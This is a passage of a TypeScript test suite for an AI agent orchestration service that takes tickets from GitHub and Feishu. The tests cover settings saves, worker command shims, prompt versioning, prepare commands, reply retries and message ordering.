        { enabled: true, config: { ...runtime.store.settings().sources.github!.config, ...config } }, runtime.store.blockRevision('source:github'), origin)
    await expect(save({ cli: OTHER() }, 'tool')).rejects.toThrow('can only be changed in the management panel')
    answers[`${OTHER()} api repos/acme/widgets --jq {name: .full_name, push: .permissions.push}`] = '{"name":"acme/widgets","push":false}\n'
    await expect(save({ cli: OTHER() })).rejects.toMatchObject({ code: 'repositoryReadOnly', values: { account: 'agent-bot' } })
    expect(restarts).not.toHaveBeenCalled()
    answers[`${OTHER()} api repos/acme/widgets --jq {name: .full_name, push: .permissions.push}`] = '{"name":"acme/widgets","push":true}\n'
    expect(await save({ cli: OTHER() })).toMatchObject({ saved: true, restarting: true })
    await vi.waitFor(() => expect(restarts).toHaveBeenCalledTimes(1))
    // Other fields of the Source take effect without a restart.
    expect(await save({ pollSeconds: 120 })).toMatchObject({ saved: true, restarting: false })
    expect(restarts).toHaveBeenCalledTimes(1)
    expect((await runtime.settings.save('executor', { ...runtime.store.settings().executor, prepare: 'true' }, runtime.store.blockRevision('executor'), 'panel')).restarting).toBe(false)
    // A save of another block during the account check is kept: the check runs first, then the save merges.
    const pending = save({ cli: AGENT() })
    await runtime.settings.save('policy', { ...runtime.store.settings().policy, rules: [] }, runtime.store.blockRevision('policy'), 'panel')
    await pending
    expect(runtime.store.settings().policy.rules).toEqual([])
    expect(runtime.store.settings().sources.github!.config).toMatchObject({ cli: AGENT() })
    const feishuSave = (cli: string) => runtime.settings.save('source:feishu', { enabled: true, config: { ...runtime.store.settings().sources.feishu!.config, cli } },
        runtime.store.blockRevision('source:feishu'), 'panel')
    expect(await feishuSave('')).toMatchObject({ restarting: true })
    answers[`${BOT()} config strict-mode`] = 'strict-mode: off (source: profile)'
    await expect(feishuSave(BOT())).rejects.toMatchObject({ code: 'feishuUserIdentity', values: { mode: 'off' } })
})

it('lists Tickets that wait on a person with where to answer them, as the overview does', async () => {
    const { ticket, sessionId } = await acceptedTicket()
    await runTool(sessionId, 'orchestrator_report', { state: 'progress', summary: 'need a decision', human_action: '按钮用哪种颜色？' })
    expect(ticketList(viewsOf(runtime), 'person', 0, 20).items).toEqual([expect.objectContaining({ id: ticket.id, stage: 'person', reply: expect.objectContaining({ source: 'feishu' }) })])
})

it('pauses and resumes processing as its own action, a setting outside every block, which keeps an Executor settings draft valid', async () => {
    const revision = runtime.store.blockRevision('executor')
    expect(await runtime.settings.pause(true, 'panel')).toEqual({ paused: true })
    expect(runtime.store.settings().paused).toBe(true)
    expect(runtime.store.blockRevision('executor')).toBe(revision)
    // A draft of the Executor settings started before the pause still saves, and keeps the pause; the executor block has no pause.
    const draft = runtime.store.settings().executor
    await expect(runtime.settings.save('executor', { ...draft, paused: false }, revision, 'panel')).rejects.toThrow('paused')
    await runtime.settings.save('executor', { ...draft, maxWorkers: 5 }, revision, 'panel')
    expect(runtime.store.settings()).toMatchObject({ paused: true, executor: { maxWorkers: 5 } })
    // The orchestrator pauses and resumes the same way, through the settings tool's pause block.
    await runTool(runtime.masterId, 'orchestrator_settings_save', { block: 'pause', value: { paused: false }, revision: 0 })
    expect(runtime.store.settings().paused).toBe(false)
})

it('runs setup again while the Feishu bot check failed, and restores the process environment when git fails its check', async () => {
    answers[`${BOT()} config strict-mode`] = 'strict-mode: off (source: profile)'
    const next = await restart()
    await next.ready
    expect(next.configured()).toBe(true)
    expect(next.feishuProblem?.code).toBe('feishuUserIdentity')
    next.checkSetup()
    await vi.waitFor(() => expect(restarts).toHaveBeenCalledTimes(1))
    answers[HELPERS] = 'file:/home/me/.gitconfig\0!gh auth git-credential\0'
    const broken = await restart()
    await broken.ready
    expect(broken.setupProblem).toMatchObject({ place: 'deployment', code: 'gitTooOld' })
    expect(process.env.GIT_CONFIG_GLOBAL).toBeUndefined()
    expect(process.env.PATH?.split(':')).not.toContain(join(directory, 'worker-bin'))
})

it('writes worker shims and the agent environment from the configuration only, and restores the environment on stop', async () => {
    const bin = join(directory, 'worker-bin')
    expect(readdirSync(bin).sort()).toEqual(['gh', 'lark-cli'])
    expect(readFileSync(join(bin, 'lark-cli'), 'utf8')).toContain(`exec '${BOT()}'`)
    runtime.store.saveSettings({ ...runtime.store.settings(), executor: { ...runtime.store.settings().executor, blockedCommands: ['personal-gh'] } })
    const next = await restart({}, { feishu: null })
    await next.ready
    expect(readdirSync(bin).sort()).toEqual(['gh', 'lark-cli', 'personal-gh'])
    expect(readFileSync(join(bin, 'personal-gh'), 'utf8')).toContain('personal-gh is blocked in this installation; use gh, which acts as agent-bot.')
    expect(readFileSync(join(bin, 'lark-cli'), 'utf8')).toContain('lark-cli is unavailable: this installation has no Feishu bot.')
    expect(readFileSync(join(bin, 'gh'), 'utf8')).toContain(`exec '${AGENT()}'`)
    expect(readFileSync(workerGitConfig(directory), 'utf8')).toContain(`[credential "https://github.com"]\n\thelper = "${credentialHelper(AGENT())}"`)
    expect(process.env).toMatchObject({ GIT_CONFIG_GLOBAL: workerGitConfig(directory), GIT_CONFIG_NOSYSTEM: '1' })
    expect(process.env.GIT_AUTHOR_NAME).toBeUndefined()
    expect(process.env.PATH?.split(':')[0]).toBe(bin)
    await next.stop()
    expect(process.env.GIT_CONFIG_GLOBAL).toBeUndefined()
    expect(process.env.PATH?.split(':')).not.toContain(bin)
})

it('waits for setup when the shim directory holds a file dsh-superagent did not write, and leaves the file alone', async () => {
    writeFileSync(join(directory, 'worker-bin', 'my-script'), '#!/bin/sh\n')
    const next = await restart()
    await next.ready
    expect(next.configured()).toBe(false)
    expect(next.setupProblem).toMatchObject({ place: 'deployment', code: 'foreignFile', values: { file: join(directory, 'worker-bin', 'my-script') } })
    expect(readFileSync(join(directory, 'worker-bin', 'my-script'), 'utf8')).toBe('#!/bin/sh\n')
    await next.stop()
})

it('rewrites the blocked-command shims when the Executor settings change them, without a restart', async () => {
    const bin = join(directory, 'worker-bin')
    const save = (blockedCommands: string[]) => runtime.settings.save('executor', { ...runtime.store.settings().executor, blockedCommands }, runtime.store.blockRevision('executor'), 'panel')
    expect(await save(['personal-gh'])).toMatchObject({ saved: true, restarting: false })
    expect(readdirSync(bin).sort()).toEqual(['gh', 'lark-cli', 'personal-gh'])
    await save([])
    expect(readdirSync(bin).sort()).toEqual(['gh', 'lark-cli'])
    // The commands workers need cannot be blocked.
    await expect(save(['gh'])).rejects.toThrow()
    expect(restarts).not.toHaveBeenCalled()
})

it('tells both roles the execution environment through a generated prompt section, and each worker its own ticket\'s', async () => {
    const preview = runtime.prompts.preview(runtime.prompts.current().config)
    const section = preview.parts.worker.at(-1)!
    expect(section.name).toBe('runtime/environment')
    for (const line of ['- DSH_SUPERAGENT_GITHUB_REPOSITORY = "acme/widgets"', '- DSH_SUPERAGENT_GITHUB_ACCOUNT = "agent-bot"', '- DSH_SUPERAGENT_GITHUB_COMMIT_EMAIL = "7+agent-bot@users.noreply.github.com"']) expect(section.text).toContain(line)
    expect(section.text).not.toContain('MERGE_ACCOUNT')
    // Outside a ticket there is no ticket directory.
    expect(section.text).not.toContain('DSH_SUPERAGENT_DIR')
    // The main Session's Policy section follows it.
    expect(preview.orchestrator).toContain(`${section.text}\n\n## Policy`)
    const { ticket, sessionId } = await acceptedTicket()
    expect(sections.get(sessionId)!.text({})).toContain(`- DSH_SUPERAGENT_DIR = ${JSON.stringify(ticket.execution!.directory)}`)
    expect(sections.get(runtime.masterId)!.text({})).not.toContain('DSH_SUPERAGENT_DIR')
    const next = await restart({}, { feishu: null })
    await next.ready
    expect(Object.keys(next.prompts.preview(next.prompts.current().config).skills)).not.toContain('feishu')
})

it('lets a worker read the prompt version it works under and the ones it worked under before, also after a restart, and no other', async () => {
    const { sessionId } = await acceptedTicket()
    const save = () => { const { config, revision } = runtime.prompts.current(); return runtime.prompts.save({ ...config, delivery: `${config.delivery}.` }, revision, 'panel').revision }
    // A model request reads the system prompt, which binds the Session to the version current then.
    const request = () => sections.get(sessionId)!.text({ signal: new AbortController().signal })
    const read = (resource: string) => runTool(sessionId, 'orchestrator_read', { resource })
    const first = save(), second = save()
    request()
    await expect(read(`prompts/${first}`)).rejects.toThrow('inaccessible prompt version')
    const third = save()
    // Until its next request it works under the version it read; after it, it may still read that one.
    expect(await read('prompts/current')).toMatchObject({ resource: `prompts/${second}` })
    request()
    expect(await read('prompts/current')).toMatchObject({ resource: `prompts/${third}` })
    expect(await read(`prompts/${second}`)).toMatchObject({ resource: `prompts/${second}` })
    expect(runtime.sessions.status().sessions).toContainEqual({ sessionId, revision: third })
    const next = await restart()
    await next.ready
    expect([next.sessions.promptVersion(sessionId).revision, next.sessions.mayRead(sessionId, second), next.sessions.mayRead(sessionId, first)])
        .toEqual([third, true, false])
})

it('passes team text with template braces to every Session literally, without reading them as prompt variables', async () => {
    const delivery = 'Pin the build to ${{ github.sha }}; keep {{x}} as written.'
    const current = runtime.prompts.current()
    runtime.prompts.save({ ...current.config, delivery }, current.revision, 'panel')
    const { sessionId } = await acceptedTicket()
    for (const id of [runtime.masterId, sessionId]) {
        const section = sections.get(id)!
        const text = renderPrompt({ sections: [{ name: section.name, text: section.text({}), interpolate: section.interpolate }], contexts: [], tools: [], variables: {} })
        expect(text).toContain(delivery)
    }
})

it('leaves auto-merge to the delivery requirements, with the agent\'s own gh and the line threshold', async () => {
    const { ticket } = await acceptedTicket()
    expect(runtime.ticketEnvironment(ticket).map(variable => variable.key)).not.toContain('DSH_SUPERAGENT_GITHUB_MERGE_ACCOUNT')
    expect(ticket.mandate).not.toHaveProperty('autoMergeLineLimit')
    const delivery = runtime.prompts.current().config.delivery
    expect(delivery).toContain('it changes fewer than 200 lines (additions plus deletions);')
    // Auto-merge is never enabled as the agent account; only a merge CLI the section names enables it.
    expect(delivery).toContain('Never enable auto-merge as the agent account')
    expect(delivery).toContain('<merge CLI> pr merge <number> --auto --merge --match-head-commit <sha>')
    expect(runtime.prompts.preview(runtime.prompts.current().config).worker).not.toContain('gh-merge')
})

it('runs the prepare command once for a new ticket, under the execution root with the ticket\'s environment, and fails the ticket with its output', async () => {
    const prepare = (command: string) => runtime.store.saveSettings({ ...runtime.store.settings(), executor: { ...runtime.store.settings().executor, prepare: command } })
    const runs = () => subprocess.spawn.mock.calls.map(([spec]) => spec as { argv: string[]; cwd: string; env?: Record<string, string> }).filter(spec => spec.argv[0] === 'sh')
    prepare('git -C /srv/widgets worktree add "$DSH_SUPERAGENT_DIR" -b "agent/$DSH_SUPERAGENT_NAME"')
    const { ticket } = await acceptedTicket()
    expect(runs()).toEqual([expect.objectContaining({
        argv: ['sh', '-c', 'git -C /srv/widgets worktree add "$DSH_SUPERAGENT_DIR" -b "agent/$DSH_SUPERAGENT_NAME"'], cwd: join(directory, 'work'),
        env: expect.objectContaining({ DSH_SUPERAGENT_DIR: ticket.execution!.directory, DSH_SUPERAGENT_NAME: ticket.execution!.name, DSH_SUPERAGENT_GITHUB_REPOSITORY: 'acme/widgets', DSH_SUPERAGENT_FEISHU_CHAT: CHAT })
    })])
    // A retry reuses the prepared directory.
    await runTool(currentWorkerSessionId(ticket)!, 'orchestrator_report', { state: 'failed', summary: 'offline' })
    await runtime.engine.retryTicket(ticket.id)
    await runtime.idle()
    expect(runs()).toHaveLength(1)
    answers['sh -c exit 3'] = new Error('fatal: no such clone')
    prepare('exit 3')
    const failed = await acceptedTicket(feishu('9', '@bot 修一下标题'))
    await runtime.idle()
    expect(runtime.store.tickets.get(failed.ticket.id)!.assignments.at(-1)).toMatchObject({ report: expect.objectContaining({ state: 'failed', summary: expect.stringContaining('The prepare command failed: fatal: no such clone') }) })
    expect(waitsForPerson(runtime.store.tickets.get(failed.ticket.id)!)).toBe(true)
})

it('counts a ticket whose directory the host prepared before prepare commands existed as prepared', async () => {
    const { ticket, sessionId } = await acceptedTicket()
    await runTool(sessionId, 'orchestrator_report', { state: 'failed', summary: 'offline' })
    // A ticket from before prepare commands has its worktree.
    const stored = runtime.store.tickets.get(ticket.id)!
    runtime.store.tickets.save({ ...stored, execution: { ...stored.execution!, directory } })
    runtime.store.saveSettings({ ...runtime.store.settings(), executor: { ...runtime.store.settings().executor, prepare: 'exit 1' } })
    subprocess.spawn.mockClear()
    await runtime.engine.retryTicket(ticket.id)
    await runtime.idle()
    expect(subprocess.spawn.mock.calls.some(([spec]) => spec.argv[0] === 'sh')).toBe(false)
    expect(runtime.store.tickets.get(ticket.id)!.assignments.at(-1)!.state).toBe('running')
})

it('runs a GitHub-only deployment: the GitHub part of the Policy decides alone, and the Feishu part has nothing to sync', async () => {
    const next = await restart({}, { feishu: null })
    await next.ready
    expect(next.health).not.toHaveProperty('feishu')
    expect(next.health).not.toHaveProperty('sync:feishu')
    const problems = () => overviewOf(next).problems
    const unregister = next.sources.register(githubKind)
    expect(next.health.github).toEqual({ state: 'starting', detail: '' })
    const policy = next.store.settings().policy
    await next.settings.save('policy', { ...policy, sources: {} }, next.store.blockRevision('policy'), 'panel')
    expect(problems()).toContainEqual({ kind: 'no-allowed' })
    await next.settings.save('policy', { ...policy, sources: { github: { allowed: [{ id: 'bob' }] } } }, next.store.blockRevision('policy'), 'panel')
    expect(next.store.settings().policy.sources).toEqual({ github: { allowed: [{ id: 'bob' }], admission: {} } })
    expect(problems()).not.toContainEqual({ kind: 'no-allowed' })
    await expect(next.settings.save('policy', { ...next.store.settings().policy, sources: { github: { allowed: [{ name: 'Nobody' }] } } }, next.store.blockRevision('policy'), 'panel')).rejects.toThrow()
    await expect(next.settings.sync('feishu')).rejects.toThrow('nothing to sync from')
    unregister()
    expect(next.health).not.toHaveProperty('github')
})


it('credits each human reviewer once in the default delivery requirements on every commit of the PR, never with an empty commit', async () => {
    const delivery = runtime.prompts.current().config.delivery
    expect(delivery).toContain('Co-authored-by: <name or login> <id+login@users.noreply.github.com>')
    expect(delivery).toContain('on every commit of the PR branch')
    expect(delivery).toContain('git filter-branch -f --msg-filter')
    expect(delivery).toContain('Never push an empty commit to credit a reviewer.')
    expect(delivery).toContain('Do not credit bots')
})

it('shows a failed reply as a problem with its attempts, an error of the reply effects after three, until it is withdrawn', async () => {
    const { trigger } = await acceptedTicket()
    vi.spyOn(Commands.prototype, 'lark').mockRejectedValue(new Error('internal error (2200)'))
    runtime.outbox.send({ id: 'stuck', channel: trigger.channel!, text: '已合并。', kind: 'notice' })
    const outgoing = () => overviewOf(runtime).problems.filter(problem => problem.kind === 'outgoing')
    const at = async (ms: number) => {
        vi.useFakeTimers({ toFake: ['Date'], now: Date.now() + ms })
        try { await runtime.sendReplies() } finally { vi.useRealTimers() }
    }
    await runtime.sendReplies()
    expect(outgoing()).toEqual([{ kind: 'outgoing', outgoing: expect.objectContaining({ id: 'stuck', attempts: 1, error: expect.stringContaining('2200') }) }])
    expect(runtime.health.reply).toMatchObject({ state: 'ready', detail: expect.stringContaining('1 waiting') })
    // Its retries come after 5 and then 10 more seconds.
    await at(5000); await at(15_000)
    expect(runtime.health.reply).toMatchObject({ state: 'error', detail: expect.stringContaining('2200') })
    expect(runtime.health.runtime).toMatchObject({ state: 'ready' })
    // A withdrawn reply takes its effect with it, which clears the error at once.
    runtime.outbox.withdraw('stuck')
    expect([outgoing(), runtime.health.reply, runtime.effects.pending('reply', 'stuck')])
        .toEqual([[], expect.objectContaining({ state: 'ready', detail: 'Nothing waiting' }), false])
})

describe('the order of a Ticket\'s messages to one conversation', () => {
    const sent: string[] = []
    const refused = new Set<string>()
    let a: Awaited<ReturnType<typeof acceptedTicket>>
    let b: Awaited<ReturnType<typeof acceptedTicket>>
    // Every ticket-bound intent names its live ExecutionRef; the Outbox refuses a ticketId-only one (R1 §7.2).
    const message = (id: string, ticket: Awaited<ReturnType<typeof acceptedTicket>>, channel = feishuChannel(CHAT, 'om_1')) =>
        ({ id, channel, text: id, kind: 'reply' as const, ticketId: ticket.ticket.id, execution: executionRefOf(ticket.ticket)! })
    const at = async (ms: number) => {
        vi.useFakeTimers({ toFake: ['Date'], now: Date.now() + ms })
        try { await runtime.sendReplies() } finally { vi.useRealTimers() }
    }
    beforeEach(async () => {
        sent.length = 0; refused.clear()
        a = await acceptedTicket(feishu('1', '@bot 修一下'))
        b = await acceptedTicket(feishu('2', '@bot 再修一个'))
        vi.spyOn(runtime.sources, 'send').mockImplementation(async message => {
            if (refused.has(message.id)) throw new Error('internal error (2200)')
            sent.push(message.id)
            return 'sent'
        })
    })
    it('sends a Ticket\'s later result after its acknowledgement that failed once, and holds no other Ticket\'s message in the chat', async () => {
        refused.add('ack-a')
        runtime.outbox.send(message('ack-a', a))
        await runtime.sendReplies()
        refused.delete('ack-a')
        runtime.outbox.send(message('result-a', a))
        // Another Ticket in the same chat, and the same Ticket in an Issue, are other orders.
        runtime.outbox.send(message('ack-b', b, feishuChannel(CHAT, 'om_2')))
        runtime.outbox.send(message('issue-a', a, githubChannel(7)))
        await runtime.sendReplies()
        expect([runtime.outbox.status('result-a'), sent]).toEqual(['pending', ['ack-b', 'issue-a']])
        await at(5000)
        expect(sent).toEqual(['ack-b', 'issue-a', 'ack-a', 'result-a'])
    })
    it('stops holding a Ticket\'s later messages behind one that failed three times, which the overview shows', async () => {
        refused.add('ack-a')
        runtime.outbox.send(message('ack-a', a))
        await runtime.sendReplies()
        runtime.outbox.send(message('result-a', a))
        // Its retries come after 5 and then 10 more seconds; the third failure releases the result.
        await at(5000)
        expect(sent).toEqual([])
        await at(15_000)
        expect(sent).toEqual(['result-a'])
        expect(overviewOf(runtime).problems).toContainEqual({ kind: 'outgoing', outgoing: expect.objectContaining({ id: 'ack-a', attempts: 3 }) })
    })
})

it('keeps the receipt of a message withdrawn while it went out, so its id is not queued again', async () => {
    const { trigger } = await acceptedTicket()
    vi.spyOn(runtime.sources, 'send').mockImplementation(async message => { runtime.outbox.withdraw(message.id); return 'sent' })
    runtime.outbox.send({ id: 'raced', channel: trigger.channel!, text: 'Done', kind: 'reply' })
    await runtime.sendReplies()
    runtime.outbox.send({ id: 'raced', channel: trigger.channel!, text: 'Again', kind: 'reply' })
    expect([runtime.store.receipts.get('raced'), runtime.effects.pending('reply')]).toEqual([expect.objectContaining({ text: 'Done', status: 'sent' }), false])
})

it('resumes only the ticket that roots the thread, not every ended ticket on it', async () => {
    const first = await acceptedTicket()
    const other = feishu('30', '@bot 顺手把这里也改了', { root_id: undefined })
    await receive(other)
    await route({ kind: 'attach', ticket_id: first.ticket.id, trigger_id: other.id })
    // A request on the first ticket's thread becomes a second ticket there once the first's worker hands it back.
    const another = feishu('31', '@bot 另一件事', { root_id: 'om_1' })
    await receive(another)
    await runTool(first.sessionId, 'orchestrator_trigger_handback', { trigger_id: another.id, reason: 'Another change.' })
    const second = await acceptedTicket(another)
    for (const ticket of [first, second]) await runTool(ticket.sessionId, 'orchestrator_report', { state: 'dropped', summary: 'nothing to do' })
    const followUp = feishu('32', '还有问题', { mentions: [], root_id: 'om_1', sender_id: 'ou_guest' })
    await receive(followUp)
    // The follow-up roots at om_1, which is the first ticket's origin message: only it resumes (R1 §7.1), never both.
    await vi.waitFor(() => expect(runtime.store.tickets.get(first.ticket.id)!.ended).toBeUndefined(), { timeout: 3000 })
    expect(runtime.store.tickets.get(second.ticket.id)!.ended).toBeDefined()
    expect(runtime.store.triggers.disposition(followUp.id)).toMatchObject({ fanout: [first.ticket.id] })
})

it('attaches a message to an ended ticket and so resumes it', async () => {
    const { ticket, sessionId } = await acceptedTicket()
    await runTool(sessionId, 'orchestrator_report', { state: 'dropped', summary: 'nothing to do' })
    const other = feishu('40', '@bot 上次那个改动还要改一下', { root_id: undefined })
    await receive(other)
    await route({ kind: 'attach', ticket_id: ticket.id, trigger_id: other.id })
    await vi.waitFor(() => expect(runtime.store.tickets.get(ticket.id)!.ended).toBeUndefined())
    expect(runtime.store.tickets.get(ticket.id)!.assignments).toHaveLength(2)
})

it('rereads a Source\'s display names on request, reports the new ones and keeps the list when the read fails', async () => {
    runtime.store.set('source-labels:feishu', { oc_team: 'Team' })
    const lark = vi.spyOn(Commands.prototype, 'lark').mockResolvedValue({ chats: [{ chat_id: 'oc_team', name: 'Team' }, { chat_id: 'oc_new', name: 'New chat' }] })
    expect(await runtime.settings.refreshLabels('feishu')).toEqual({ added: ['New chat'] })
    expect(lark).toHaveBeenCalledWith(['im', '+chat-list', '--page-all', '--page-size', '100'])
    expect(runtime.store.get('source-labels:feishu')).toEqual({ oc_team: 'Team', oc_new: 'New chat' })
    lark.mockRejectedValue(new Error('token expired'))
    await expect(runtime.settings.refreshLabels('feishu')).rejects.toThrow('token expired')
    expect(runtime.store.get('source-labels:feishu')).toEqual({ oc_team: 'Team', oc_new: 'New chat' })
    await expect(runtime.settings.refreshLabels('github')).rejects.toThrow('no names to refresh')
})

it('drops a message only when its conversation is gone or not listened to, newest drop first, and keeps it while its Source is off', async () => {
    const channel = feishu('7', 'x').channel!
    // Messages of no Ticket keep no order, so none waits behind another.
    const queue = (id: string, address: Record<string, string>) => { runtime.outbox.send({ id, channel: { ...channel, address }, text: '已合并。', kind: 'notice' }) }
    queue('gone-reply', channel.address)
    queue('failing-reply', { ...channel.address, messageId: 'om_8' })
    vi.mocked(Commands.prototype.lark).mockImplementation(async args => {
        const replying = args.join(' ')
        if (replying.includes('om_7')) throw new CliError('the message was withdrawn', 230011)
        if (replying.includes('om_9')) return {}
        // Text that names a withdrawal is no answer from Feishu that the conversation is gone.
        throw new Error('Request failed: withdrawn tokens are not recalled messages')
    })
    await runtime.sendReplies()
    // The Feishu Channel reads the recall code as gone; any other failure keeps the reply for a retry.
    expect(runtime.store.replyStatus('gone-reply')).toBe('dropped')
    expect(runtime.store.replyStatus('failing-reply')).toBe('pending')
    const settings = runtime.store.settings(), feishuSource = settings.sources.feishu!
    runtime.store.saveSettings({ ...settings, sources: { ...settings.sources, feishu: { ...feishuSource, enabled: false } } })
    queue('off-reply', { ...channel.address, messageId: 'om_9' })
    queue('ignored-reply', { chatId: 'oc_elsewhere', messageId: 'om_10' })
    await runtime.sendReplies()
    expect([runtime.store.replyStatus('off-reply'), runtime.store.replyStatus('ignored-reply')]).toEqual(['pending', 'pending'])
    // Once the Source is on again, the messages that waited go out or are dropped when they are tried again, after 5 seconds.
    runtime.store.saveSettings(settings)
    vi.useFakeTimers({ toFake: ['Date'], now: Date.now() + 5000 })
    try { await runtime.sendReplies() } finally { vi.useRealTimers() }
    expect([runtime.store.replyStatus('off-reply'), runtime.store.replyStatus('ignored-reply')]).toEqual(['sent', 'dropped'])
    const dropped = ((await api('GET', 'sources')).body as unknown as { dropped: { id: string }[] }[]).flatMap(source => source.dropped)
    expect(dropped).toMatchObject([{ id: 'ignored-reply', dropped: { reason: 'channelIgnored' } }, { id: 'gone-reply', dropped: { reason: 'channelGone' } }])
})

it('reports a dropped acknowledgement as dropped, with its Ticket on the Source status and in the last day\'s flow — R2 关闭旧直发旁路（§8.2/UT18）', async () => {
    const { sessionId, ticket } = await acceptedTicket()
    expectLegacyReplyToolsAbsent(runtime.masterId, sessionId)
    const followup = feishu('10', '还有这个', { mentions: [], root_id: 'om_1' })
    await receive(followup)
    vi.mocked(Commands.prototype.lark).mockRejectedValue(new CliError('the message was withdrawn', 230011))
    expect(await engineReply({ purpose: 'acknowledgement', ticketId: ticket.id, triggerId: followup.id, text: '收到，也处理这个。' })).toMatchObject({ status: 'dropped' })
    expect(await runTool(runtime.masterId, 'orchestrator_read', { resource: `trigger/${followup.id}` })).toMatchObject({ acknowledgement: 'dropped' })
    const dropped = ((await api('GET', 'sources')).body as unknown as { dropped: unknown[] }[]).flatMap(source => source.dropped)
    expect(dropped).toMatchObject([{ id: key('ack', followup.id), ticket: { id: ticket.id, title: ticket.title } }])
    expect(overviewOf(runtime).flow.dropped).toBe(1)
})

it('refuses a settings save with an unknown model or a Source kind that is not installed, an oversized prompt, an unknown revision and a malformed path with 4xx', async () => {
    const request = async (method: string, path: string, body?: unknown) => {
        let status = 0, text = ''
        const chunks = body === undefined ? [] : [Buffer.from(JSON.stringify(body))]
        const req = { method, url: `/orchestrator/api/${path}`, headers: { host: '127.0.0.1:3082', 'x-orchestrator-request': '1' }, async *[Symbol.asyncIterator]() { yield* chunks } }
        await http(req, { writeHead: (code: number) => { status = code }, end: (data: string) => { text = data } })
        return { status, body: JSON.parse(text) as Record<string, unknown> }
    }
    vi.mocked(services.llm as { resolveCallConfig: ReturnType<typeof vi.fn> }).resolveCallConfig.mockRejectedValueOnce(new Error('unknown provider nowhere'))
    const evalBlock = { ...runtime.store.settings().eval, model: { provider: 'nowhere', model: 'x' } }
    expect(await request('PUT', 'settings/eval', { value: evalBlock, revision: runtime.store.blockRevision('eval') }))
        .toMatchObject({ status: 400, body: { code: 'modelUnavailable', values: { block: 'eval', error: 'unknown provider nowhere' } } })
    const stored = runtime.store.settings()
    runtime.store.saveSettings({ ...stored, sources: { ...stored.sources, slack: { enabled: false, config: {} } } })
    expect(await request('PUT', 'settings/source:slack', { value: { enabled: true, config: {} }, revision: 0 }))
        .toMatchObject({ status: 400, body: { code: 'sourceNotInstalled', values: { source: 'slack' } } })
    const huge = { ...runtime.prompts.current().config, delivery: 'x'.repeat(runtime.machine.promptMaxChars.get()) }
    expect(await request('POST', 'prompts/preview', huge)).toMatchObject({ status: 400, body: { code: 'promptTooLong' } })
    expect(await request('PUT', 'prompts', { config: huge, baseRevision: runtime.prompts.current().revision })).toMatchObject({ status: 400, body: { code: 'promptTooLong' } })
    // An override of a part this version does not have is refused, not missing.
    expect(await request('PUT', 'prompts', {
        config: { ...runtime.prompts.current().config, overrides: { 'runtime/nothing': { text: 'x' } } },
        baseRevision: runtime.prompts.current().revision
    })).toMatchObject({ status: 400, body: { code: 'unknownPromptPart' } })
    expect(await request('GET', 'prompts?revision=99')).toMatchObject({ status: 404, body: { code: 'unknownPromptRevision' } })
    expect(await request('GET', 'threads/%E0%A4%A')).toEqual({ status: 400, body: { error: 'A path segment has a malformed escape' } })
})

it('records a report, the PR it binds and its relay together, or none of them', async () => {
    const { ticket, sessionId } = await acceptedTicket()
    deliveries.mockClear()
    const before = runtime.store.tickets.get(ticket.id)!
    // A report the Engine refuses binds no PR, though the PR itself could be bound.
    await expect(runTool(sessionId, 'orchestrator_report', { state: 'ready', summary: 'done', pr_number: 42, human_action: 'Ship it?' })).rejects.toThrow()
    // A PR the pull request rules refuse records no report.
    vi.mocked(Commands.prototype.gh).mockImplementation(async args => args[1]?.includes('/pulls/')
        ? { state: 'open', user: { login: 'someone' }, html_url: 'https://github.com/acme/widgets/pull/7', head: { ref: 'feature/other', sha: 'h', repo: { full_name: 'acme/widgets' } } }
        : { default_branch: 'master', permissions: { push: true } })
    await expect(runTool(sessionId, 'orchestrator_report', { state: 'progress', summary: 'pr open', pr_number: 7, human_action: 'Desktop too?' })).rejects.toThrow()
    const after = runtime.store.tickets.get(ticket.id)!
    expect(after).not.toHaveProperty('follows')
    expect(after).not.toHaveProperty('attention')
    expect(after.assignments).toEqual(before.assignments)
    await runtime.idle()
    expect(relays(runtime.masterId)).toEqual([])
})

it('tells the main Session of each requeue of the same Trigger', async () => {
    const stranger = commentTrigger({ id: 4, body: 'still wrong', user: { login: 'someone' }, html_url: 'https://github.com/acme/widgets/pull/8#issuecomment-4', created_at: '2026-09-09T00:00:00Z' },
        { number: 8, isPr: true, url: 'https://github.com/acme/widgets/pull/8' }, 'conversation', 'agent-bot')
    await receive(stranger)
    const requeued = () => agents.get(runtime.masterId)!.inject.mock.calls.filter(([message]) => JSON.stringify(message).includes('trigger_requeued')).length
    expect(runtime.engine.reevaluate(stranger.id)).toBe(true)
    await runtime.idle()
    expect(runtime.engine.reevaluate(stranger.id)).toBe(true)
    await runtime.idle()
    expect(requeued()).toBe(2)
})

it('keeps internal IM reply limits while the model-side reply/ack entrypoints stay closed — R2 关闭旧直发旁路（§8.2/UT18）', async () => {
    const { ticket, sessionId } = await acceptedTicket()
    expectLegacyReplyToolsAbsent(runtime.masterId, sessionId)
    const long = Array.from({ length: IM_WORDS + 1 }, () => 'word').join(' ')
    await runTool(sessionId, 'orchestrator_report', { state: 'ready', summary: 'reviewed' })
    expect(() => runtime.engine.reply({ ticketId: ticket.id, purpose: 'result', text: long })).toThrow(`maximum is ${IM_WORDS}`)
    expect(ALLOWED_LOCAL_TOOLS).not.toContain('orchestrator_reply')
    expect(ALLOWED_LOCAL_TOOLS).not.toContain('orchestrator_ack')
})

it('refuses a second process on the same state directory before it opens the database, so it migrates nothing', () => {
    // A database the running build would read as schema 10 stays as it is.
    const db = new DatabaseSync(join(directory, 'orchestrator.sqlite'))
    db.prepare("UPDATE kv SET value='10' WHERE key='schema'").run()
    db.close()
    const ctx = new Context()
    for (const [name, service] of Object.entries(services)) ctx.reflect.provide(name, service)
    expect(() => new Runtime(ctx, testMachine({ stateDir: directory }), vi.fn())).toThrow(/already being held/)
    expect(runtime.store.get(KV.store.schema)).toBe(10)
    runtime.store.set(KV.store.schema, SCHEMA_VERSION)
})

it('applies a changed prompt size limit to the next save and request without a restart', async () => {
    const limit = reference(100000)
    const next = await restart({ promptMaxChars: limit })
    await next.ready
    const put = async (config: unknown) => {
        let status = 0, text = ''
        const chunks = [Buffer.from(JSON.stringify({ config, baseRevision: next.prompts.current().revision }))]
        const req = { method: 'PUT', url: '/orchestrator/api/prompts', headers: { host: '127.0.0.1:3082', 'x-orchestrator-request': '1' }, async *[Symbol.asyncIterator]() { yield* chunks } }
        await http(req, { writeHead: (code: number) => { status = code }, end: (data: string) => { text = data } })
        return { status, body: JSON.parse(text) as Record<string, unknown> }
    }
    const config = next.prompts.current().config
    const size = JSON.stringify(config).length
    expect(await put({ ...config, delivery: 'x'.repeat(size) })).toMatchObject({ status: 200 })
    // The loader commits a lower limit in place; the next save reads it.
    limit.set(size + 1000)
